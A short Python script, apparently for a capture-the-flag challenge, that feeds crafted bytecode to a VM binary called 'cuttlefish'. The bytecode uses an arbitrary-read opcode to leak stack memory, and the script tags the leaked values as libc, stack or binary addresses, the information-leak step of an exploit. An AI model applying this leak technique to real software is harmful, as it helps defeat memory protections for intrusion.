import subprocess, struct, os, time, threading

LD="./ld-linux-x86-64.so.2"; LIB="."; BIN="./cuttlefish"
def LOADIMM(r,imm): return bytes([0x10,r])+struct.pack("<Q",imm&((1<<64)-1))
def ARBREAD(d,i):  return bytes([0x30,d,i])
def OUT(r):        return bytes([0x40,r])
def IN(r):         return bytes([0x41,r])

LOW,HIGH=16,120
prog=b""
for idx in range(LOW,HIGH):
    prog+=LOADIMM(0,idx)+ARBREAD(1,0)+OUT(1)
prog+=IN(2)
payload=struct.pack("<I",len(prog))+prog
nslots=HIGH-LOW

p=subprocess.Popen([LD,"--library-path",LIB,BIN],stdin=subprocess.PIPE,
                   stdout=subprocess.PIPE,stderr=subprocess.STDOUT,cwd=os.path.expanduser("~/cuttle"))
p.stdin.write(payload); p.stdin.flush()

# read banner line
banner=b""
while not banner.endswith(b"\n"):
    banner+=p.stdout.read(1)
# read nslots*8 bytes
data=p.stdout.read(nslots*8)
# process blocked on IN now -> grab maps
maps=open(f"/proc/{p.pid}/maps").read()
# unblock
p.stdin.write(b"\x00"*8); p.stdin.flush()
p.wait(timeout=5)

# parse maps for libc and stack ranges
libc_lo=libc_hi=stack_lo=stack_hi=bin_lo=bin_hi=None
for line in maps.splitlines():
    parts=line.split()
    rng=parts[0]; lo,hi=[int(x,16) for x in rng.split("-")]
    path=parts[-1] if len(parts)>=6 else ""
    if "libc.so.6" in path:
        libc_lo=lo if libc_lo is None else min(libc_lo,lo); libc_hi=hi
    if path=="[stack]":
        stack_lo,stack_hi=lo,hi
    if "cuttlefish" in path:
        bin_lo=lo if bin_lo is None else min(bin_lo,lo); bin_hi=hi

print("banner:",banner)
print(f"libc:  {hex(libc_lo)}-{hex(libc_hi)}")
print(f"stack: {hex(stack_lo)}-{hex(stack_hi)}")
print(f"bin:   {hex(bin_lo)}-{hex(bin_hi)}")
print("--- slots ---")
for n in range(nslots):
    idx=LOW+n
    val=struct.unpack("<Q",data[n*8:n*8+8])[0]
    tag=""
    if libc_lo and libc_lo<=val<libc_hi: tag=f"LIBC +{hex(val-libc_lo)}"
    elif stack_lo and stack_lo<=val<stack_hi: tag=f"STACK ({hex(val)})"
    elif bin_lo and bin_lo<=val<bin_hi: tag=f"BIN +{hex(val-bin_lo)}"
    print(f"idx {idx:3d} (0x{idx:02x}): {val:#018x}  {tag}")
